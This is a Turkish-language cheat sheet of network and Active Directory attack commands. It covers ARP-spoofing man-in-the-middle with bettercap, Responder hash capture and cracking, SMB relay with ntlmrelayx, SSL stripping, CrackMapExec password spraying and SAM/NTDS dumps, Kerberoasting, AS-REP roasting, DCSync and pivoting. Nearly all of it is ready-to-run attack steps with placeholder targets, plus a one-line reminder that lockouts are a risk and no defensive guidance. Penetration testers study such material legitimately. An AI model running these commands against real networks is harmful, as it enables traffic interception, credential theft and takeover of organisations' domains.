# 🌐 Ağ Saldırıları

> MITM saldırıları, ARP poisoning, Responder ile hash yakalama, SMB relay, VLAN hopping ve ağ protokol saldırıları.

---

## 🎭 Man-in-the-Middle (MITM)

```text
Saldırgan iki taraf arasına girerek trafiği dinler/değiştirir.

Normal:   PC ────────────────── Router ── İnternet
MITM:     PC ── Saldırgan ─── Router ── İnternet
              ↑ Tüm trafik buradan geçer
```

### ARP Spoofing ile MITM

```bash
# IP Forwarding aktif et (trafik kesmeyeceksen)
echo 1 > /proc/sys/net/ipv4/ip_forward
sysctl -w net.ipv4.ip_forward=1

# Arpspoof (dsniff paketi)
sudo apt install dsniff -y

# İki yönde ARP zehirleme
sudo arpspoof -i eth0 -t 192.168.1.100 192.168.1.1   # Kurban → Router
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.100   # Router → Kurban

# Bettercap (modern, kapsamlı)
sudo bettercap -iface eth0

bettercap> net.probe on            # Ağdaki cihazları bul
bettercap> net.show                # Cihazları göster
bettercap> set arp.spoof.targets 192.168.1.100
bettercap> arp.spoof on
bettercap> net.sniff on            # Trafik dinle
bettercap> http.proxy on           # HTTP proxy
bettercap> https.proxy on          # HTTPS proxy (SSL stripping)
```

---

## 🧲 Responder — NetBIOS/LLMNR Zehirleme

```bash
# Responder çalıştır
sudo responder -I eth0
sudo responder -I eth0 -w -d -P   # Wpad + HTTP + Basic Auth

# Çalışma mantığı:
# Windows istemci → "FILESERVER ismi nerede?" (LLMNR/NBT-NS)
# Responder     → "Ben!" diye cevap verir
# Windows       → NTLMv2 hash göndererek kimlik doğrular
# Responder     → Hash'i kaydeder

# Hash'ler burada:
cat /usr/share/responder/logs/SMB-NTLMv2-*.txt

# Yakalanan hash'i kır
hashcat -m 5600 ntlmv2_hash.txt rockyou.txt
```

---

## 🔁 SMB Relay Saldırısı

```bash
# Ön koşul: SMB Signing devre dışı, admin yetkisi

# SMB Signing kontrolü
crackmapexec smb 192.168.1.0/24 --gen-relay-list relay_hedefler.txt
nmap --script=smb-security-mode -p 445 192.168.1.0/24

# Responder + ntlmrelayx kombinasyonu

# Adım 1: Responder'ı SMB ve HTTP kapalı çalıştır
sudo nano /etc/responder/Responder.conf
# SMB = Off
# HTTP = Off
sudo responder -I eth0 -r -d -w

# Adım 2: ntlmrelayx çalıştır
sudo python3 impacket/ntlmrelayx.py -tf relay_hedefler.txt -smb2support
# Veya etkileşimli kabuk için:
sudo python3 impacket/ntlmrelayx.py -tf relay_hedefler.txt -smb2support -i
```

---

## 🔍 Ağ Dinleme (Sniffing)

```bash
# tcpdump
sudo tcpdump -i eth0 -w yakalama.pcap
sudo tcpdump -i eth0 port 80 -A              # HTTP içerik
sudo tcpdump -i eth0 'tcp port 21' -A        # FTP (cleartext!)
sudo tcpdump -i eth0 'tcp port 23' -A        # Telnet (cleartext!)
sudo tcpdump -i eth0 host 192.168.1.100

# Wireshark filtreleri
# http.request.method == "POST"              → Form verileri
# ftp                                        → FTP komutları
# telnet                                     → Telnet oturumu
# smtp || pop || imap                        → Email içeriği
# http contains "password"                   → Cleartext parola
```

---

## 🔓 SSL Stripping

```bash
# Bettercap ile SSL stripping
sudo bettercap -iface eth0

bettercap> set arp.spoof.targets 192.168.1.100
bettercap> arp.spoof on
bettercap> set https.proxy.sslstrip true
bettercap> https.proxy on
bettercap> net.sniff on

# sslstrip (eski yöntem)
sudo sslstrip -l 10000 &
sudo iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-ports 10000
```

---

## 📡 CrackMapExec (CME)

```bash
# SMB keşfi
crackmapexec smb 192.168.1.0/24

# Kimlik doğrulama
crackmapexec smb 192.168.1.0/24 -u administrator -p 'P@ss123'

# Hash ile
crackmapexec smb 192.168.1.0/24 -u administrator -H 'NT_HASH'

# Komut çalıştır
crackmapexec smb 192.168.1.10 -u admin -p 'parola' -x 'whoami'
crackmapexec smb 192.168.1.10 -u admin -p 'parola' -X 'Get-Process'  # PowerShell

# Paylaşım listesi
crackmapexec smb 192.168.1.10 -u admin -p 'parola' --shares

# Hash dump
crackmapexec smb 192.168.1.10 -u admin -p 'parola' --sam
crackmapexec smb 192.168.1.10 -u admin -p 'parola' --ntds  # Domain controller

# Spray saldırısı (hesap kilitleme dikkat!)
crackmapexec smb 192.168.1.0/24 -u kullaniciler.txt -p 'Sirket2024!'
```

---

## 🏢 Active Directory Saldırıları

```bash
# Bloodhound — AD ilişki analizi
sudo apt install bloodhound neo4j -y

# Veri topla (SharpHound)
SharpHound.exe -c All
# veya
python3 bloodhound-python -d hedef.local -u kullanici -p parola -ns 192.168.1.10 -c All

# Neo4j başlat
sudo neo4j start
sudo bloodhound &

# Kerberoasting
python3 impacket/GetUserSPNs.py hedef.local/kullanici:parola -dc-ip 192.168.1.10 -request
hashcat -m 13100 tgs_hash.txt rockyou.txt

# AS-REP Roasting (pre-auth devre dışı hesaplar)
python3 impacket/GetNPUsers.py hedef.local/ -usersfile kullanicilar.txt -dc-ip 192.168.1.10
hashcat -m 18200 asrep_hash.txt rockyou.txt

# DCSync (Domain Admin yetkisi gerekir)
python3 impacket/secretsdump.py hedef.local/administrator:parola@192.168.1.10
```

---

## 🔀 Pivot ve Tünel

```bash
# SSH tünel
ssh -L 8080:iç_sunucu:80 kullanici@pivot_makine      # Local port forward
ssh -R 4444:localhost:4444 kullanici@uzak_makine      # Remote forward
ssh -D 1080 kullanici@pivot_makine                    # SOCKS proxy

# Proxychains
sudo nano /etc/proxychains4.conf
# socks5 127.0.0.1 1080

proxychains nmap -sT 10.10.10.5
proxychains crackmapexec smb 10.10.10.0/24

# Meterpreter pivot
meterpreter> route add 10.10.10.0 255.255.255.0 1    # Session 1 üzerinden
msf6> use auxiliary/scanner/smb/smb_ms17_010
msf6> set RHOSTS 10.10.10.5
msf6> run
```

---

## 🎯 Özet

```diff
+ ARP Spoofing → Bettercap ile kolay MITM kurulumu
+ Responder LLMNR/NBT-NS zehirleyerek NTLMv2 hash yakalar
+ SMB Relay imzasız SMB olan hedeflere hash relay eder
+ crackmapexec ağdaki tüm SMB sunucuları hızlıca tarar
+ Kerberoasting servis hesabı hash'lerini parolasız alır
+ Bloodhound AD ortamında saldırı yollarını görselleştirir
+ Cleartext protokoller (FTP, Telnet, HTTP) tcpdump ile dinlenir
+ Proxychains iç ağ segmentlerine erişim sağlar
```
